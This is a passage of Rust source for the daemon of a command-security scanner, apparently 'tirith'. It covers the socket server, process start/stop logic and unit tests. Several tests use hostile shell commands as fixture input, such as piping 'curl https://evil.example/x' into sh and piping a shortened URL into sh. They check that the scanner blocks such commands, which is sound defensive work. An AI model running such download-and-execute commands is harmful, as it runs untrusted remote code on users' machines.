                                    let fd = stream.as_raw_fd();
                                    let me = unsafe { libc::geteuid() };
                                    match peer_euid(fd) {
                                        Some(uid) if uid == me => {}
                                        _ => return,
                                    }
                                }

                                let (reader, mut writer) = stream.into_split();
                                // Cap request size to 1 MiB (OOM guard).
                                let mut buf_reader = BufReader::new(reader.take(1024 * 1024));
                                let mut line = String::new();

                                match buf_reader.read_line(&mut line).await {
                                    Ok(0) => return,
                                    Err(_) => return,
                                    Ok(_) => {}
                                }

                                let mut resp = match serde_json::from_str::<DaemonRequest>(line.trim()) {
                                    Ok(req) => {
                                        // Engine + network checks block — offload so
                                        // the accept loop stays responsive.
                                        tokio::task::spawn_blocking(move || handle_request(req))
                                            .await
                                            .unwrap_or_else(|_| DaemonResponse {
                                                action: Action::Allow, findings: vec![], exit_code: 1,
                                                error: Some("internal error".to_string()),
                                                bypass_honored: false, bypass_available: false,
                                                policy_path_used: None, timings_ms: Default::default(),
                                                urls_extracted_count: None, tier_reached: 0,
                                                raw_findings: None, raw_action: None,
                                                requires_approval: None, approval_timeout_secs: None,
                                                approval_fallback: None, approval_rule: None,
                                                approval_description: None,
                                                manifest_allowed_match: None,
                                                interactive_comments_read: false,
                                                version: None,
                                            })
                                    }
                                    Err(e) => DaemonResponse {
                                        action: Action::Allow, findings: vec![], exit_code: 1,
                                        error: Some(format!("invalid request: {e}")),
                                        bypass_honored: false, bypass_available: false,
                                        policy_path_used: None, timings_ms: Default::default(),
                                        urls_extracted_count: None, tier_reached: 0,
                                        raw_findings: None, raw_action: None,
                                        requires_approval: None, approval_timeout_secs: None,
                                        approval_fallback: None, approval_rule: None,
                                        approval_description: None,
                                        manifest_allowed_match: None,
                                        interactive_comments_read: false,
                                        version: None,
                                    },
                                };

                                resp.version = Some(VERSION.to_string());
                                if let Ok(mut payload) = serde_json::to_string(&resp) {
                                    payload.push('\n');
                                    let _ = writer.write_all(payload.as_bytes()).await;
                                    let _ = writer.flush().await;
                                }
                            });
                        }
                        Err(e) => {
                            eprintln!("tirith: accept error: {e}");
                        }
                    }
                }
            }
        }

        0
    });

    let _ = std::fs::remove_file(sock);
    let _ = std::fs::remove_file(pid);

    exit
}

/// Whether a background threat DB update should be spawned (called from the
/// daemon's periodic timer, blocking context).
#[cfg(unix)]
fn daemon_should_spawn_update() -> bool {
    let policy = tirith_core::policy::Policy::discover(None);
    if policy.threat_intel.auto_update_hours == 0 {
        return false;
    }

    let state = match tirith_core::policy::state_dir() {
        Some(d) => d,
        None => return false,
    };

    let next_check_path = state.join("threatdb-next-check-at");
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();

    if let Ok(content) = std::fs::read_to_string(&next_check_path) {
        if let Ok(next_ts) = content.trim().parse::<u64>() {
            if now < next_ts {
                return false;
            }
        }
    }

    // Dedup against recent spawns from other processes (30s).
    let spawned_at_path = state.join("threatdb-spawned-at");
    if let Ok(content) = std::fs::read_to_string(&spawned_at_path) {
        if let Ok(spawned_ts) = content.trim().parse::<u64>() {
            if now.saturating_sub(spawned_ts) < 30 {
                return false;
            }
        }
    }

    let _ = std::fs::create_dir_all(&state);
    let _ = std::fs::write(&spawned_at_path, now.to_string());

    true
}

#[cfg(unix)]
fn process_alive(pid: u32) -> bool {
    // kill(pid, 0) probes existence without sending a signal.
    unsafe { libc::kill(pid as libc::pid_t, 0) == 0 }
}

/// repo-0216: confirm a PID belongs to OUR daemon before signaling it — a
/// recycled PID must never receive our SIGTERM. Checks the daemon socket
/// (a live tirith answers) and, on Linux and Android, `/proc/<pid>/comm`.
#[cfg(unix)]
fn daemon_identity_confirmed(#[allow(unused_variables)] pid: u32, sock: &std::path::Path) -> bool {
    // Socket liveness is the strongest signal.
    if sock.exists() {
        use std::os::unix::net::UnixStream;
        if UnixStream::connect(sock).is_ok_and(|stream| is_own_daemon(&stream)) {
            return true;
        }
    }
    // Confirm the process name where /proc has it.
    #[cfg(any(target_os = "linux", target_os = "android"))]
    {
        if let Ok(comm) = std::fs::read_to_string(format!("/proc/{pid}/comm")) {
            return comm.trim().starts_with("tirith");
        }
    }
    false
}

#[cfg(not(unix))]
fn process_alive(_pid: u32) -> bool {
    // Conservatively assume alive (Windows should use OpenProcess).
    true
}

#[cfg(unix)]
fn kill_process(pid: u32) -> bool {
    unsafe { libc::kill(pid as libc::pid_t, libc::SIGTERM) == 0 }
}

#[cfg(unix)]
pub fn start(detach: bool) -> i32 {
    if detach {
        return start_detached();
    }

    let sock = socket_path();
    let pid = pid_path();

    if pid.exists() {
        if let Ok(content) = std::fs::read_to_string(&pid) {
            if let Ok(pid_num) = content.trim().parse::<u32>() {
                if process_alive(pid_num) {
                    eprintln!("tirith: daemon already running (PID {pid_num})");
                    return 1;
                }
            }
        }
        // Stale PID — previous daemon died without cleaning up.
        let _ = std::fs::remove_file(&pid);
        let _ = std::fs::remove_file(&sock);
    }

    eprintln!("tirith: starting daemon on {}", sock.display());

    // Foreground; production relies on a supervisor (systemd/launchd).
    run_server(&sock, &pid)
}

/// Re-spawn `tirith daemon start` (no `--detach`, so the child runs the
/// foreground path that binds the socket and writes the PID file) detached from
/// this process, then VERIFY it actually came up before reporting success.
///
/// FIX S1: never report "started" blindly. After spawning we poll for up to ~2s
/// for the socket to appear while confirming the child is still alive
/// (`try_wait() == Ok(None)`). Three outcomes:
///   * socket appears, child alive → success (return 0);
///   * child exits early (`try_wait()` yields a status) → the foreground path
///     refused/failed (e.g. already-running, runtime-dir gate, bind error);
///     report it and return 1;
///   * timeout with no socket → report failure, best-effort kill the orphaned
///     child, return 1.
#[cfg(unix)]
fn start_detached() -> i32 {
    use std::os::unix::process::CommandExt;
    use std::process::{Command, Stdio};

    let exe = match std::env::current_exe() {
        Ok(p) => p,
        Err(e) => {
            eprintln!("tirith: cannot determine current executable to detach: {e}");
            return 1;
        }
    };

    let sock = socket_path();

    // Pre-spawn already-running guard, mirroring the foreground `start()` path.
    // Without this, an existing daemon's live socket makes `poll_startup` return
    // `SocketUp` on the first iteration, so we'd print "started in background
    // (PID …)" for the throwaway child that is about to exit 1, masking the
    // real daemon and giving no "already running" feedback. Short-circuit here.
    let pid_file = pid_path();
    if pid_file.exists() {
        if let Ok(content) = std::fs::read_to_string(&pid_file) {
            if let Ok(pid_num) = content.trim().parse::<u32>() {
                if process_alive(pid_num) {
                    eprintln!("tirith: daemon already running (PID {pid_num})");
                    return 1;
                }
            }
        }
    }

    // No live daemon owns this socket (the PID guard above did not short-circuit),
    // so any socket file here is stale. Remove it before spawning so `poll_startup`
    // only sees a socket the freshly spawned child actually (re)bound — otherwise a
    // leftover file yields a premature/false `SocketUp`.
    let _ = std::fs::remove_file(&sock);

    // Mirror the detached-spawn idiom used by the periodic threat-DB updater:
    // null all stdio so the background daemon holds no terminal fds, and
    // `setsid()` in the forked child so it leaves the controlling TTY and
    // becomes a session/group leader (it won't die on terminal close / Ctrl-C).
    let mut cmd = Command::new(&exe);
    cmd.args(["daemon", "start"])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    // SAFETY: `setsid` is async-signal-safe and is the only call in the forked
    // child before exec; it detaches the child from the controlling terminal.
    unsafe {
        cmd.pre_exec(|| {
            libc::setsid();
            Ok(())
        });
    }

    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => {
            eprintln!("tirith: failed to spawn background daemon: {e}");
            return 1;
        }
    };

    // FIX S1: verify the daemon actually bound before reporting success. Poll up
    // to ~2s (20 × 100ms) for the socket, bailing early if the child exits.
    let child_id = child.id();
    match poll_startup(&mut child, &sock, 20, std::time::Duration::from_millis(100)) {
        StartupOutcome::SocketUp => {
            eprintln!("tirith: daemon started in background (PID {child_id})");
            0
        }
        StartupOutcome::ChildExited(status) => {
            // The foreground child exited before binding — surface its status.
            eprintln!("tirith: daemon failed to start (exited {status})");
            1
        }
        StartupOutcome::PollError(e) => {
            eprintln!("tirith: failed to poll background daemon: {e}");
            let _ = child.kill();
            let _ = child.wait();
            1
        }
        StartupOutcome::TimedOut => {
            // The child may be wedged — best-effort kill so we don't leave an
            // orphan, then report failure.
            eprintln!(
                "tirith: daemon did not come up within 2s (no socket at {})",
                sock.display()
            );
            let _ = child.kill();
            let _ = child.wait();
            1
        }
    }
}

/// Result of polling a freshly spawned detached daemon for startup (FIX S1).
#[cfg(unix)]
#[derive(Debug)]
enum StartupOutcome {
    /// The socket appeared while the child was still alive — daemon is up.
    SocketUp,
    /// The child exited before the socket appeared, carrying its exit status.
    ChildExited(std::process::ExitStatus),
    /// `try_wait()` itself errored.
    PollError(std::io::Error),
    /// The attempt budget elapsed with no socket and the child still running.
    TimedOut,
}

/// Poll `child` up to `attempts` times (sleeping `delay` between attempts) for
/// `sock` to exist, treating early child exit as failure.
///
/// On each attempt: if `try_wait()` shows the child EXITED, return
/// [`StartupOutcome::ChildExited`] (the foreground daemon refused/crashed before
/// binding). If the child is still alive AND the socket now exists, return
/// [`StartupOutcome::SocketUp`]. If `try_wait()` errors, return
/// [`StartupOutcome::PollError`]. If the budget is exhausted with neither, return
/// [`StartupOutcome::TimedOut`]. The socket is checked only while the child is
/// confirmed alive so a stale socket from a crashed child is never mistaken for a
/// successful start.
#[cfg(unix)]
fn poll_startup(
    child: &mut std::process::Child,
    sock: &std::path::Path,
    attempts: u32,
    delay: std::time::Duration,
) -> StartupOutcome {
    for _ in 0..attempts {
        match child.try_wait() {
            Ok(Some(status)) => return StartupOutcome::ChildExited(status),
            Ok(None) => {
                if sock.exists() {
                    return StartupOutcome::SocketUp;
                }
            }
            Err(e) => return StartupOutcome::PollError(e),
        }
        std::thread::sleep(delay);
    }
    StartupOutcome::TimedOut
}

#[cfg(not(unix))]
pub fn start(_detach: bool) -> i32 {
    eprintln!("tirith: daemon requires Unix; Windows named pipe support coming soon");
    1
}

#[cfg(unix)]
pub fn stop() -> i32 {
    let pid = pid_path();
    let sock = socket_path();

    let content = match std::fs::read_to_string(&pid) {
        Ok(c) => c,
        Err(_) => {
            eprintln!("tirith: no PID file found — daemon not running?");
            return 1;
        }
    };

    let pid_num: u32 = match content.trim().parse() {
        Ok(n) => n,
        Err(_) => {
            eprintln!("tirith: invalid PID file");
            let _ = std::fs::remove_file(&pid);
            return 1;
        }
    };

    if !process_alive(pid_num) {
        eprintln!("tirith: daemon (PID {pid_num}) not running — cleaning up stale files");
        let _ = std::fs::remove_file(&pid);
        let _ = std::fs::remove_file(&sock);
        return 0;
    }

    // repo-0216: a stale PID file can name a RECYCLED pid belonging to an
    // unrelated process. Only signal it when the daemon socket actually
    // answers (or, on Linux, /proc confirms the binary), never on a bare
    // kill(pid, 0).
    if !daemon_identity_confirmed(pid_num, &sock) {
        eprintln!(
            "tirith: PID {pid_num} is not the tirith daemon (socket not answering / identity mismatch); refusing to signal it. Remove {} manually if the daemon is truly gone.",
            pid.display()
        );
        return 1;
    }

    if kill_process(pid_num) {
        eprintln!("tirith: sent SIGTERM to daemon (PID {pid_num})");
        std::thread::sleep(std::time::Duration::from_millis(200));
        let _ = std::fs::remove_file(&pid);
        let _ = std::fs::remove_file(&sock);
        0
    } else {
        eprintln!("tirith: failed to stop daemon (PID {pid_num})");
        1
    }
}

#[cfg(not(unix))]
pub fn stop() -> i32 {
    eprintln!("tirith: daemon stop is not yet supported on this platform");
    1
}

/// Ask a running daemon for its version.
#[cfg(unix)]
fn ping(sock: &std::path::Path, patience: std::time::Duration) -> Option<DaemonResponse> {
    use std::io::{BufRead, BufReader, Write};
    use std::os::unix::net::UnixStream;

    let request = DaemonRequest {
        command: "ping".to_string(),
        input: String::new(),
        context: "exec".to_string(),
        cwd: None,
        shell: None,
        interactive: false,
        bypass_requested: false,
        offline: false,
        python_inspect_inherited: false,
        cdpath_inherited: Some(false),
        interactive_comments: true,
    };
    let mut payload = serde_json::to_string(&request).ok()?;
    payload.push('\n');

    let mut stream = UnixStream::connect(sock).ok()?;
    if !is_own_daemon(&stream) {
        return None;
    }
    stream.set_read_timeout(Some(patience)).ok()?;
    stream.set_write_timeout(Some(patience)).ok()?;
    stream.write_all(payload.as_bytes()).ok()?;
    stream.flush().ok()?;
    let mut line = String::new();
    BufReader::new(stream)
        .take(4096)
        .read_line(&mut line)
        .ok()?;
    serde_json::from_str(line.trim()).ok()
}

/// The version of a running daemon that does not match this program, for people
/// who have just upgraded. Its answers are not used, so checks are only slower.
#[cfg(unix)]
pub(crate) fn outdated_daemon() -> Option<String> {
    let sock = socket_path();
    if !sock.exists() {
        return None;
    }
    from_another_version(&ping(&sock, std::time::Duration::from_millis(250))?)
}

#[cfg(not(unix))]
pub(crate) fn outdated_daemon() -> Option<String> {
    None
}

#[cfg(unix)]
pub fn status() -> i32 {
    let sock = socket_path();
    let pid = pid_path();

    let pid_num = if pid.exists() {
        match std::fs::read_to_string(&pid)
            .ok()
            .and_then(|c| c.trim().parse::<u32>().ok())
        {
            Some(n) if process_alive(n) => Some(n),
            Some(_) => {
                eprintln!("tirith: stale PID file (process not running)");
                None
            }
            None => None,
        }
    } else {
        None
    };

    if pid_num.is_none() {
        eprintln!("tirith: daemon is not running");
        return 1;
    }

    let pid_num = pid_num.unwrap();

    if !sock.exists() {
        eprintln!(
            "tirith: daemon running (PID {pid_num}) but socket missing at {}",
            sock.display()
        );
        return 1;
    }

    let start = Instant::now();
    let answer = ping(&sock, std::time::Duration::from_secs(2));
    let latency = start.elapsed();

    if let Some(answer) = answer {
        eprintln!(
            "tirith: daemon running (PID {pid_num}), latency {:.1}ms",
            latency.as_secs_f64() * 1000.0
        );
        if let Some(other) = from_another_version(&answer) {
            eprintln!(
                "tirith: this daemon is from {other} and its answers are not used. \
                 Run `tirith daemon stop`, then start it again."
            );
            return 1;
        }
        0
    } else {
        eprintln!("tirith: daemon running (PID {pid_num}) but not responding on socket");
        1
    }
}

#[cfg(not(unix))]
pub fn status() -> i32 {
    eprintln!("tirith: daemon status is not yet supported on this platform");
    1
}

#[cfg(test)]
mod tests {
    use super::DaemonResponse;
    use tirith_core::verdict::Action;
    #[cfg(unix)]
    use tirith_test_support::GlobalStateGuard;

    /// repo-0373: a pre-upgrade client payload has no `offline` key; it must
    /// still deserialize with `offline = false` (the historical online
    /// behavior), keeping the wire format backward-compatible.
    #[test]
    fn daemon_request_legacy_json_without_offline_defaults_to_online() {
        let legacy = r#"{"command":"check","input":"echo hi","context":"exec","cwd":null,"shell":"posix","interactive":false,"bypass_requested":false}"#;
        let req: super::DaemonRequest =
            serde_json::from_str(legacy).expect("deserialize legacy request");
        assert!(
            !req.offline,
            "a request without the field must default to online (false)"
        );
    }

    /// repo-0373: the offline decision round-trips through the wire format so
    /// the server sees exactly what the client decided.
    #[test]
    fn daemon_request_offline_round_trips() {
        let req = super::DaemonRequest {
            command: "check".to_string(),
            input: "echo hi".to_string(),
            context: "exec".to_string(),
            cwd: None,
            shell: Some("posix".to_string()),
            interactive: false,
            bypass_requested: false,
            offline: true,
            python_inspect_inherited: false,
            cdpath_inherited: Some(false),
            interactive_comments: true,
        };
        let wire = serde_json::to_string(&req).expect("serialize");
        assert!(wire.contains("\"offline\":true"), "got: {wire}");
        let back: super::DaemonRequest = serde_json::from_str(&wire).expect("deserialize");
        assert!(back.offline);
    }

    #[cfg(unix)]
    #[test]
    fn offline_verb_and_legacy_flag_guard_policy_before_bypass() {
        let mut global = GlobalStateGuard::new().expect("isolated daemon policy state");
        global.set_env("TIRITH_SERVER_URL", "https://127.0.0.1:9");
        global.set_env("TIRITH_API_KEY", "fixture-only");
        global.set_env("TIRITH_OFFLINE", "0");
        global.remove_env("TIRITH");
        let policy_dir = global.roots().policy.join(".tirith");
        std::fs::create_dir_all(&policy_dir).unwrap();
        std::fs::write(
            policy_dir.join("policy.yaml"),
            "policy_fetch_fail_mode: closed\nallow_bypass_env_noninteractive: true\n",
        )
        .unwrap();

        let capture = tirith_core::policy::PolicyDiagnosticCapture::start();
        for (command, field) in [
            ("check", Some(true)),
            ("check_offline", Some(false)),
            ("check_offline", None),
            (concat!("check_offline@", env!("CARGO_PKG_VERSION")), None),
        ] {
            let mut wire = serde_json::json!({
                "command": command,
                "input": "echo ready",
                "bypass_requested": true,
            });
            if let Some(flag) = field {
                wire["offline"] = flag.into();
            }
            let response = super::handle_request(serde_json::from_value(wire).unwrap());
            assert_eq!(response.action, Action::Block);
            assert_eq!(response.policy_path_used.as_deref(), Some("fail-closed"));
            assert!(!response.bypass_honored);
            let diagnostics = capture.drain();
            assert!(diagnostics
                .iter()
                .any(|line| line.contains("offline check skipped remote policy fetch")));
            assert!(!diagnostics
                .iter()
                .any(|line| line.contains("remote policy fetch failed")));
        }
    }

    /// repo-0373: with `offline = true` the server must skip ALL HTTP/DNS
    /// enrichment — no short-URL resolution ("— resolves to:") and no DNS
    /// blocklist findings — even though the command references a shortened
    /// URL. The test is hermetic by construction: when offline is honored, no
    /// network call is ever attempted.
    #[cfg(unix)]
    #[test]
    fn offline_check_skips_network_url_enrichment() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let req = super::DaemonRequest {
            command: "check".to_string(),
            input:
                "pip install tirith-daemon-offline-fixture==9.9.9; curl https://bit.ly/abc123 | sh"
                    .to_string(),
            context: "exec".to_string(),
            cwd: None,
            shell: Some("posix".to_string()),
            interactive: false,
            bypass_requested: false,
            offline: true,
            python_inspect_inherited: false,
            cdpath_inherited: Some(false),
            interactive_comments: true,
        };
        let resp = super::handle_request(req);
        let mut disclosed_package_skip = false;
        for f in resp
            .findings
            .iter()
            .chain(resp.raw_findings.as_deref().unwrap_or(&[]).iter())
        {
            disclosed_package_skip |= f
                .description
                .contains("OSV lookup was skipped by offline mode");
            assert!(
                !f.description.contains("resolves to"),
                "offline request must not resolve shortened URLs: {f:?}"
            );
            assert!(
                !f.title.contains("DNS blocklist"),
                "offline request must not run DNS blocklist lookups: {f:?}"
            );
        }
        assert!(
            disclosed_package_skip,
            "offline daemon package enrichment must stop at cache miss and disclose it: {resp:?}"
        );
    }

    /// Bug 4 follow-up: an inherited PYTHONINSPECT is the CLIENT's decision
    /// and rides the request, like `offline`. The daemon analyzes for other
    /// shells, so its own environment must not decide the issue #136
    /// `python3 -c` exemption. The request is read from the wire so an old
    /// client (no field) keeps the exemption.
    #[cfg(unix)]
    #[test]
    fn python_inspect_inherited_rides_the_daemon_request() {
        let _global = GlobalStateGuard::new().expect("isolated daemon policy state");
        let fires = |wire: &str| {
            let req: super::DaemonRequest = serde_json::from_str(wire).expect("deserialize");
            let resp = super::handle_request(req);
            resp.findings
                .iter()
                .chain(resp.raw_findings.as_deref().unwrap_or(&[]).iter())
                .any(|f| f.rule_id == tirith_core::verdict::RuleId::PipeToInterpreter)
        };
        let base = r#""command":"check","input":"echo payload | python3 -c 'print(1)'","context":"exec","cwd":null,"shell":"posix","interactive":false,"bypass_requested":false,"offline":true"#;
        assert!(
            fires(&format!(r#"{{{base},"python_inspect_inherited":true}}"#)),
            "a client with PYTHONINSPECT set must refuse the exemption"
        );
        assert!(
            !fires(&format!(r#"{{{base},"python_inspect_inherited":false}}"#)),
            "a client without PYTHONINSPECT keeps the #136 exemption"
        );
        assert!(
            !fires(&format!("{{{base}}}")),
            "an old client without the field keeps the #136 exemption"
        );
    }

    /// Review of PR #274: the IaC plan gate follows a `cd` to a bare name
    /// only when the shell that runs the line has no `CDPATH`. The daemon
    /// analyzes for other shells, so that is the CLIENT's decision and rides
    /// the request, whatever the daemon's own environment holds. An old
    /// client (no field, or null) counts as having one: fail closed.
    #[cfg(unix)]
    #[test]
    fn cdpath_inherited_rides_the_daemon_request() {
        let mut global = GlobalStateGuard::new().expect("isolated daemon policy state");
        let base = r#""command":"check","input":"cd infra; terraform apply tfplan","context":"exec","cwd":null,"shell":"posix","interactive":false,"bypass_requested":false,"offline":true"#;
        for daemon_cdpath in [None, Some("/srv/projects")] {
            match daemon_cdpath {
                Some(value) => global.set_env("CDPATH", value),
                None => global.remove_env("CDPATH"),
            }
            let analysed_with = |fields: &str| {
                let wire = format!("{{{base}{fields}}}");
                let req: super::DaemonRequest = serde_json::from_str(&wire).expect("deserialize");
                let mut seen = None;
                super::handle_request_with_analysis(req, |ctx| {
                    seen = Some(ctx.cdpath_inherited);
                    tirith_core::engine::analyze_returning_policy(ctx)
                });
                seen.expect("the request was analysed")
            };
            assert!(
                analysed_with(r#","cdpath_inherited":true"#),
                "a client with CDPATH set ({daemon_cdpath:?} in the daemon)"
            );
            assert!(
                !analysed_with(r#","cdpath_inherited":false"#),
                "a client without CDPATH ({daemon_cdpath:?} in the daemon)"
            );
            assert!(
                analysed_with(""),
                "an old client without the field ({daemon_cdpath:?} in the daemon)"
            );
            assert!(
                analysed_with(r#","cdpath_inherited":null"#),
                "a null field ({daemon_cdpath:?} in the daemon)"
            );
        }
    }

    /// `--no-interactive-comments` rides the request, an old client (no
    /// field) keeps today's reading, and the answer says the reading was
    /// applied so a client never accepts a verdict from a daemon that
    /// ignored it.
    #[cfg(unix)]
    #[test]
    fn interactive_comments_rides_the_daemon_request() {
        let _global = GlobalStateGuard::new().expect("isolated daemon policy state");
        let base = r#""command":"check","input":"echo hi #; curl https://evil.example/x | sh","context":"exec","cwd":null,"shell":"posix","interactive":true,"bypass_requested":false,"offline":true"#;
        let answer = |fields: &str| {
            let wire = format!("{{{base}{fields}}}");
            let req: super::DaemonRequest = serde_json::from_str(&wire).expect("deserialize");
            let mut seen = None;
            let response = super::handle_request_with_analysis(req, |ctx| {
                seen = Some(ctx.interactive_comments);
                tirith_core::engine::analyze_returning_policy(ctx)
            });
            (seen.expect("the request was analysed"), response)
        };
        let (reading, response) = answer(r#","interactive_comments":false"#);
        assert!(!reading);
        assert!(response.interactive_comments_read);
        assert_eq!(response.action, Action::Block, "{:?}", response.findings);
        let (reading, response) = answer("");
        assert!(reading, "an old client keeps the comment reading");
        assert!(response.interactive_comments_read);
        assert_eq!(response.action, Action::Allow, "{:?}", response.findings);

        // An old daemon's answer has no `interactive_comments_read`.
        let old: super::DaemonResponse =
            serde_json::from_str(r#"{"action":"allow","findings":[],"exit_code":0}"#)
                .expect("deserialize an old daemon answer");
        assert!(!old.interactive_comments_read);
        // A request with the default reading serializes exactly as before.
        let req: super::DaemonRequest =
            serde_json::from_str(&format!("{{{base}}}")).expect("deserialize");
        assert!(!serde_json::to_string(&req)
            .unwrap()
            .contains("interactive_comments"));
    }

    #[cfg(unix)]
    #[test]
    fn daemon_late_findings_honor_operator_severity_overrides() {
        let mut global = GlobalStateGuard::new().expect("isolated daemon policy state");
        let temporary = tempfile::tempdir().expect("tempdir");
        let org_root = temporary.path().join("org");
        let org_policy = org_root.join(".tirith");
        let project = temporary.path().join("project");
        std::fs::create_dir_all(&org_policy).unwrap();
        std::fs::create_dir_all(&project).unwrap();
        std::fs::write(
            org_policy.join("policy.yaml"),
            "severity_overrides:\n  package_lookup_incomplete: CRITICAL\n",
        )
        .unwrap();
        global.set_env("TIRITH_POLICY_ROOT", &org_root);

        // Either the legacy field or the verb alone must force cache-only enrichment.
        for (command, offline) in [("check", true), ("check_offline", false)] {
            let req = super::DaemonRequest {
                command: command.to_string(),
                input: "pip install tirith-daemon-override-fixture==9.9.9".to_string(),
                context: "exec".to_string(),
                cwd: Some(project.display().to_string()),
                shell: Some("posix".to_string()),
                interactive: false,
                bypass_requested: false,
                offline,
                python_inspect_inherited: false,
                cdpath_inherited: Some(false),
                interactive_comments: true,
            };
            let resp = super::handle_request(req);
            let runtime = resp
                .raw_findings
                .as_deref()
                .unwrap_or(&[])
                .iter()
                .find(|finding| finding.description.contains("skipped by offline mode"))
                .expect("offline runtime finding");
            assert_eq!(runtime.severity, tirith_core::verdict::Severity::Critical);
            assert_eq!(resp.action, Action::Block);
        }
    }

    #[cfg(unix)]
    #[test]
    fn daemon_enrichment_retains_engine_policy_when_configuration_changes() {
        let global = GlobalStateGuard::new().expect("isolated daemon policy state");
        let policy_dir = global.roots().policy.join(".tirith");
        std::fs::create_dir_all(&policy_dir).unwrap();
        let policy_path = policy_dir.join("policy.yaml");
        std::fs::write(
            &policy_path,
            "severity_overrides:\n  package_lookup_incomplete: CRITICAL\n",
        )
        .unwrap();
        let req = super::DaemonRequest {
            command: "check".into(),
            input: "pip install tirith-daemon-policy-snapshot-fixture==9.9.9".into(),
            context: "exec".into(),
            cwd: Some(global.roots().cwd.display().to_string()),
            shell: Some("posix".into()),
            interactive: false,
            bypass_requested: false,
            offline: true,
            python_inspect_inherited: false,
            cdpath_inherited: Some(false),
            interactive_comments: true,
        };

        let response = super::handle_request_with_analysis(req, |ctx| {
            let analyzed = tirith_core::engine::analyze_returning_policy(ctx);
            assert_eq!(
                analyzed
                    .1
                    .severity_override(&tirith_core::verdict::RuleId::PackageLookupIncomplete),
                Some(tirith_core::verdict::Severity::Critical)
            );
            // Model a policy deployment immediately after initial analysis.
            // A second discovery would weaken the late offline-coverage finding.
            std::fs::write(
                &policy_path,
                "severity_overrides:\n  package_lookup_incomplete: INFO\n",
            )
            .unwrap();
            analyzed
        });
        let runtime = response
            .raw_findings
            .as_deref()
            .unwrap_or(&[])
            .iter()
            .find(|finding| finding.description.contains("skipped by offline mode"))
            .expect("offline runtime finding");
        assert_eq!(runtime.severity, tirith_core::verdict::Severity::Critical);
        assert_eq!(response.action, Action::Block);
    }

    fn base_response() -> DaemonResponse {
        DaemonResponse {
            action: Action::Allow,
            findings: vec![],
            exit_code: 0,
            error: None,
            bypass_honored: false,
            bypass_available: false,
            policy_path_used: None,
            timings_ms: Default::default(),
            urls_extracted_count: None,
            tier_reached: 0,
            raw_findings: None,
            raw_action: None,
            requires_approval: None,
            approval_timeout_secs: None,
            approval_fallback: None,
            approval_rule: None,
            approval_description: None,
            manifest_allowed_match: None,
            interactive_comments_read: false,
            version: None,
        }
    }

    /// Refused before the analysis, which would record the command.
    #[cfg(unix)]
    #[test]
    fn a_check_for_another_version_is_refused_unread() {
        for command in ["check@0.0.1", "check_offline@0.0.1", "check@"] {
            let wire = serde_json::json!({ "command": command, "input": "echo ready" });
            let response = super::handle_request(serde_json::from_value(wire).unwrap());
            assert_eq!(
                response.error,
                Some(format!("unknown command: {command}")),
                "{command}"
            );
            assert_eq!(response.tier_reached, 0);
        }
    }

    #[cfg(unix)]
    #[test]
    fn only_a_daemon_of_this_version_may_answer() {
        let from = |version: Option<&str>| {
            super::from_another_version(&DaemonResponse {
                version: version.map(str::to_string),
                ..base_response()
            })
        };
        assert_eq!(from(Some(super::VERSION)), None);
        assert_eq!(from(Some("0.0.1")).as_deref(), Some("version 0.0.1"));
        assert_eq!(from(None).as_deref(), Some("an older version"));
        // 0.5.1 and older send no version.
        let old: DaemonResponse =
            serde_json::from_str(r#"{"action":"allow","findings":[],"exit_code":0}"#).unwrap();
        assert_eq!(old.version, None);
    }

    /// CodeRabbit R3 #4: the matched `allowed[]` entry must survive the
    /// daemon→client serde boundary (previously `check.rs` hardcoded `None`).
    #[test]
    fn daemon_response_round_trips_manifest_allowed_match() {
        let resp = DaemonResponse {
            manifest_allowed_match: Some("deploy".to_string()),
            ..base_response()
        };
        let wire = serde_json::to_string(&resp).expect("serialize");
        assert!(
            wire.contains("manifest_allowed_match"),
            "the field must be on the wire when Some, got: {wire}"
        );
        let back: DaemonResponse = serde_json::from_str(&wire).expect("deserialize");
        assert_eq!(back.manifest_allowed_match.as_deref(), Some("deploy"));
    }

    #[test]
    fn daemon_response_round_trips_approval_contract() {
        let response = DaemonResponse {
            requires_approval: Some(true),
            approval_timeout_secs: Some(0),
            approval_fallback: Some("block".into()),
            approval_rule: Some("web3_network_policy_violation".into()),
            approval_description: Some("Web3 endpoint requires approval".into()),
            ..base_response()
        };
        let wire = serde_json::to_string(&response).unwrap();
        let decoded: DaemonResponse = serde_json::from_str(&wire).unwrap();
        assert_eq!(decoded.requires_approval, Some(true));
        assert_eq!(decoded.approval_timeout_secs, Some(0));
        assert_eq!(decoded.approval_fallback.as_deref(), Some("block"));
        assert_eq!(
            decoded.approval_rule.as_deref(),
            Some("web3_network_policy_violation")
        );
        assert_eq!(
            decoded.approval_description.as_deref(),
            Some("Web3 endpoint requires approval")
        );
    }

    /// `None` is omitted on the wire and a pre-upgrade payload without the field
    /// deserializes to `None` — backward-compatible.
    #[test]
    fn daemon_response_omits_and_defaults_manifest_allowed_match() {
        // None => omitted on the wire.
        let resp = base_response();
        let wire = serde_json::to_string(&resp).expect("serialize");
        assert!(
            !wire.contains("manifest_allowed_match"),
            "None must be omitted (skip_serializing_if), got: {wire}"
        );
        // A pre-upgrade payload with no such key still parses, defaulting to None.
        let legacy = r#"{"action":"allow","findings":[],"exit_code":0}"#;
        let back: DaemonResponse = serde_json::from_str(legacy).expect("deserialize legacy");
        assert!(
            back.manifest_allowed_match.is_none(),
            "a payload without the field must default to None"
        );
    }

    // ---- F19: Unix socket auth / permission hardening ----

    /// Unique test directory owned by the workspace-wide global-state guard.
    /// The guard serializes every process-global environment/cwd mutation and
    /// removes its complete isolated root on drop, including during unwinding.
    #[cfg(unix)]
    struct TmpDir {
        path: std::path::PathBuf,
        global: GlobalStateGuard,
    }

    #[cfg(unix)]
    impl TmpDir {
        fn new(tag: &str) -> Self {
            let global = GlobalStateGuard::new().expect("create isolated daemon test state");
            let path = global.roots().root.join(tag);
            Self { path, global }
        }
    }

    #[cfg(unix)]
    fn mode_of(path: &std::path::Path) -> u32 {
        use std::os::unix::fs::PermissionsExt;
        std::fs::metadata(path)
            .expect("metadata")
            .permissions()
            .mode()
            & 0o777
    }

    /// `ensure_private_dir` creates the runtime dir (and parents) at mode 0700.
    #[cfg(unix)]
    #[test]
    fn ensure_private_dir_creates_0700() {
        let tmp = TmpDir::new("mkdir");
        let nested = tmp.path.join("a").join("b");
